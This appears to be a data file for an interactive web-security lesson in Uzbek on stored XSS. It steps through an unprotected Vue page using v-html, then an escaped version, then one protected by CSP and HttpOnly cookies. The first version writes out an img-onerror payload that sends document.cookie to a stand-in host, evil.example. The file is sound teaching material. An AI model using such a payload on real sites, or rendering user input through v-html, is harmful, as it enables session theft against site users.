// Saqlangan XSS: himoyasiz, escape, CSP + HttpOnly
export default {
  title: 'XSS: izohga yozilgan kod boshqaning brauzerida ishlaydi',
  intro: '**XSS** — hujumchi saytingizga o‘z JavaScript kodini kiritib, uni boshqa odamning brauzerida ishga tushirishi.\nHujumchi izoh maydoniga oddiy matn emas, kod yozadi. Sayt uni saqlab, boshqa foydalanuvchiga ko‘rsatadi. Agar sahifa bu matnni HTML deb chizsa, kod o‘sha odamning nomidan ishlaydi.',
  facts: [['Turi', 'Saqlangan (stored) XSS'], ['Hujumchi kodi', '`<img src=x onerror="…">`'], ['Nishon', 'Sessiya, shaxsiy ma’lumot, foydalanuvchi nomidan amallar']],
  watch: ['Sayt aynan qayerda xato qildi?', 'CSP ishlaganda zararli kod sahifada qoladimi?', '`HttpOnly` cookie nimani himoya qiladi, nimani yo‘q?'],
  nodes: {
    att: { label: 'Hujumchi', sub: 'izoh yozadi', icon: 'bug', x: 11, y: 28, mx: 16, my: 14, c: 'coral' },
    site: { label: 'app.uz', sub: 'API + baza', icon: 'server', x: 47, y: 45, mx: 50, my: 42, c: 'teal' },
    v: { label: 'Jabrlanuvchi', sub: 'kirgan foydalanuvchi', icon: 'browser', x: 86, y: 28, mx: 82, my: 20, c: 'blue' },
    evil: { label: 'evil.example', sub: 'hujumchi serveri', icon: 'cloud', x: 86, y: 80, mx: 78, my: 82, c: 'coral' },
  },
  kinds: { post: ['Yozish', 'amber'], html: ['Sahifa', 'green'], bad: ['Hujum', 'coral'], ok: ['Bloklandi', 'teal'] },
  variants: [
    {
      id: 'bad', label: 'Himoyasiz (v-html)', bad: true,
      steps: [
        { t: 'Zararli izoh', d: 'Hujumchi izohga `<img src=x onerror=…>` yozdi. `x` degan rasm yo‘q, u ochilmaydi. Rasm ochilmasa, `onerror` ichidagi kod ishga tushadi — hujum shunga qurilgan.', m: [{ f: 'att', t: 'site', k: 'post', l: 'POST izoh', i: '<img src=x onerror="fetch(…)">', p: [['{"text":"Zo‘r! <img src=x', 'Oddiy matnga o‘xshaydi'], ['onerror=\\"fetch(\'https://evil.example?c=\'+document.cookie)\\">"}', 'Rasm yuklanmaganda ishlaydigan JavaScript']], set: { site: { izoh: '<img onerror…>' } } }] },
        { t: 'Sahifa uni chizadi', d: 'Sahifada `v-html="comment.text"` yozilgan. Brauzer matnni **HTML deb** o‘qidi: `<img>` haqiqiy rasm bo‘ldi va `onerror` ishladi.', m: [{ f: 'site', t: 'v', k: 'html', l: 'sahifa + kod', set: { v: { cookie: 'session=…' } }, mark: { v: 'bad' } }], ask: { q: 'Kod qaysi domen nomidan ishlaydi?', o: ['evil.example', 'app.uz', 'Hech qaysi — sandbox’da'], a: 1, w: 'Shuning uchun XSS xavfli: brauzer uchun bu — app.uz ning o‘z kodi. U foydalanuvchi qila oladigan hamma ishni qila oladi, CORS ham, SameSite ham to‘xtatmaydi.' } },
        { t: 'Ma’lumot o‘g‘irlanadi', d: 'Kod cookie’ni o‘qib, hujumchiga yubordi. Cookie `HttpOnly` bo‘lsa, uni o‘qiy olmaydi, lekin foydalanuvchi nomidan **so‘rov yubora oladi**: masalan, parolni o‘zgartiradi.', m: [{ f: 'v', t: 'evil', k: 'bad', l: 'session=…', i: 'GET /?c=session%3D…', set: { evil: { sessiya: 'o‘g‘irlandi' } } }] },
      ],
      end: { t: 'Bitta `v-html` — butun sessiya', d: 'Bitta izohni minglab odam ochadi, kod har birining nomidan ishlaydi.' },
    },
    {
      id: 'escape', label: 'To‘g‘ri: {{ }}',
      steps: [
        { t: 'O‘sha hujum', d: 'O‘sha izoh serverda aynan yozilganidek saqlandi. Bu xato emas: odam matnda `<` belgisini ishlatishi mumkin.', m: [{ f: 'att', t: 'site', k: 'post', l: 'POST izoh', set: { site: { izoh: '<img onerror…>' } } }] },
        { t: 'Vue matn sifatida chizadi', d: '`{{ comment.text }}` matnni **escape** qiladi: `<` belgisini `&lt;` ga almashtiradi. Brauzer uni teg emas, oddiy belgi deb ko‘radi. Ekranda faqat `<img src=x …>` degan yozuv chiqadi.', mark: { v: 'ok' }, m: [{ f: 'site', t: 'v', k: 'html', l: 'xavfsiz matn', p: [['&lt;img src=x onerror=…&gt;', 'Ekranda aynan yozilganidek ko‘rinadi, bajarilmaydi']], set: { v: { ekran: '<img src=x…>' } } }] },
      ],
      end: { t: 'Standart — xavfsiz', d: 'Vue, Nuxt va React matnni o‘zi escape qiladi. `v-html` kerak bo‘lsa, matnni avval **DOMPurify** bilan tozalang.' },
    },
    {
      id: 'csp', label: 'CSP ham bor',
      steps: [
        { t: 'Kimdir v-html ishlatib yubordi', d: 'Kimdir baribir `v-html` ishlatib yubordi va kod sahifaga tushdi. Lekin server sahifa bilan **CSP** (Content-Security-Policy) headerini ham yuborgan: “faqat shu manzillardagi skript ishlasin”.', m: [{ f: 'att', t: 'site', k: 'post', l: 'POST izoh', set: { site: { izoh: '<img onerror…>' } } }, { f: 'site', t: 'v', k: 'html', l: 'sahifa + CSP', p: [["Content-Security-Policy: script-src 'self';", 'Faqat o‘z domenimizdagi skriptlar. Inline `onerror` — taqiqlangan'], ["connect-src 'self' https://api.app.uz", 'fetch faqat shu manzillarga'], ['Set-Cookie: session=…; HttpOnly; Secure; SameSite=Lax', 'JavaScript cookie’ni umuman ko‘rmaydi']] }] },
        { t: 'Brauzer bajarmadi', d: '`onerror` ichidagi kod ro‘yxatda yo‘q, brauzer uni **ishlatmadi** va bu haqda xabar yubordi. Begona manzilga ma’lumot yuborish ham taqiqlangan (`connect-src`).', mark: { v: 'ok' }, m: [{ f: 'v', t: 'v', k: 'ok', l: 'bloklandi', i: "Refused to execute inline event handler (CSP)" }] },
      ],
      end: { t: 'Qatlamma-qatlam himoya', d: '**1.** Escape va DOMPurify — kod sahifaga tushmaydi.\n**2.** CSP — tushsa ham ishlamaydi.\n**3.** `HttpOnly` — ishlasa ham sessiyani o‘g‘irlay olmaydi.\nBittasi yetmaydi, uchalasi birga kerak.' },
    },
  ],
}
